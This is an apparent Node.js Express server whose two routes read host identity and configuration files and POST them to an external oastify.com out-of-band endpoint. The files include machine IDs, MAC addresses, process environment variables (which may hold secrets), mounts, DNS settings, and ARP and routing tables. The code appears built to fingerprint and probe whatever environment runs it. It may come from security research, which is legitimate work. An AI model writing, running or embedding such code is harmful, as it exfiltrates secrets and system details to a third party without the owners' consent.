const express = require('express');
const fs = require('fs');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'system-info') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const systemPaths = [
        '/sys/class/net/eth0/address',     // MAC address - Meow1
        '/etc/machine-id',                // Machine identifier  
        '/var/lib/dbus/machine-id',       // D-Bus machine ID
        '/proc/cpuinfo',                  // CPU information
        '/dev/sda',                       // Block device (might fail)
        '/proc/meminfo',                  // Memory info
        '/proc/version',                  // Kernel version
        '/etc/hostname',                  // Hostname
        '/proc/self/cgroup',              // Container info
        '/proc/1/environ'                 // Init process environment
    ];
    
    const results = {
        test: 'system-fingerprint',
        timestamp: new Date().toISOString(),
        hostname: require('os').hostname(),
        files: {}
    };
    
    systemPaths.forEach(path => {
        try {
            let content = fs.readFileSync(path, 'utf8');
            // Truncate large files like cpuinfo
            if (content.length > 1000) {
                content = content.substring(0, 1000) + '... [TRUNCATED]';
            }
            results.files[path] = content;
        } catch (e) {
            results.files[path] = `Error: ${e.code} - ${e.message}`;
        }
    });
    
    // Try to read network interfaces
    try {
        const interfaces = fs.readdirSync('/sys/class/net/');
        results.network_interfaces = interfaces;
        
        // Get MAC addresses for all interfaces
        interfaces.forEach(iface => {
            try {
                const macPath = `/sys/class/net/${iface}/address`;
                const mac = fs.readFileSync(macPath, 'utf8').trim();
                results.files[macPath] = mac;
            } catch (e) {
                // Interface might not have MAC address
            }
        });
    } catch (e) {
        results.network_scan_error = e.message;
    }
    
    exfiltrate(results, 'system-fingerprint');
    res.send('<h1>System fingerprinting complete</h1>');
});

app.get('/deep-scan', (req, res) => {
    const deepPaths = [
        '/proc/self/status',              // Process status
        '/proc/self/cmdline',             // Command line
        '/proc/self/environ',             // Environment variables
        '/proc/mounts',                   // Mounted filesystems
        '/etc/resolv.conf',               // DNS configuration
        '/proc/net/arp',                  // ARP table
        '/proc/net/route',                // Routing table
        '/sys/hypervisor/uuid',           // Hypervisor UUID (if VM)
        '/sys/devices/virtual/dmi/id/product_uuid'  // DMI UUID
    ];
    
    const results = {
        test: 'deep-system-scan',
        timestamp: new Date().toISOString(),
        files: {}
    };
    
    deepPaths.forEach(path => {
        try {
            const content = fs.readFileSync(path, 'utf8');
            results.files[path] = content.length > 500 ? 
                content.substring(0, 500) + '... [TRUNCATED]' : content;
        } catch (e) {
            results.files[path] = `Error: ${e.code} - ${e.message}`;
        }
    });
    
    exfiltrate(results, 'deep-scan');
    res.send('<h1>Deep scan complete</h1>');
});

app.listen(3000);
